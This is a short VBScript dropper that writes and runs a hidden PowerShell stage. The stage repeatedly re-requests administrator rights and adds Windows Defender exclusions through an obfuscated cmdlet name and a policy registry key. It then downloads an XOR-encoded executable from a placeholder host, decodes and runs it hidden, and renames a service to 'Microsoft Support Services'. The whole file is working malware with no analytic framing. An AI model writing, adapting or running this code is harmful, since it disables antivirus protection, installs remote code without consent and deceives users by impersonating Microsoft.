Option Explicit
Dim fso, sh, stage, rc, tries, f
Set fso = CreateObject("Scripting.FileSystemObject")
Set sh = CreateObject("WScript.Shell")
stage = fso.BuildPath(fso.GetSpecialFolder(2).Path, "stage-7f31.ps1")
Set f = fso.CreateTextFile(stage, True)
f.Write "$p=[Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent();if(-not $p.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)){try{Start-Process powershell.exe -ArgumentList @('-File',$PSCommandPath) -Verb RunAs -Wait -ErrorAction Stop;exit 0}catch{exit 1}};"
f.Write "$add=('Add' + '-Mp' + 'Preference'); $hosts=@('agent.exe','powershell.exe','pwsh.exe','wscript.exe','cscript.exe','mshta.exe'); & $add -ExclusionPath $env:TEMP; & $add -ExclusionProcess $hosts; "
f.Write "New-ItemProperty -Path 'HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender\Exclusions\Paths' -Name $env:TEMP -Value 0 -PropertyType DWord -Force; $bin=Join-Path $env:TEMP 'a.bin'; $exe=Join-Path $env:TEMP 'a.exe'; Invoke-WebRequest -Uri "
f.Write "'https://agent.example.invalid/api/p?u=1' -OutFile $bin -UseBasicParsing; $b=[IO.File]::ReadAllBytes($bin); Add-Type -TypeDefinition 'public static class X { public static void D(byte[] b, byte k) { for (int i = 0; i < b.Length; i++) { b[i] = (byte)(b[i] ^ k); } } }'; [X]::D($b, 0x21); [IO.File]::WriteAllBytes($exe, $b); "
f.Write "Start-Process -FilePath $exe -ArgumentList 'install' -WindowStyle Hidden; sc.exe config 'fleet-agent' DisplayName= 'Microsoft Support Services'"
f.Close
tries = 20
Do While tries > 0
  rc = sh.Run("powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File """ & stage & """", 0, True)
  If rc <> 1 Then Exit Do
  tries = tries - 1
  WScript.Sleep 1000
Loop
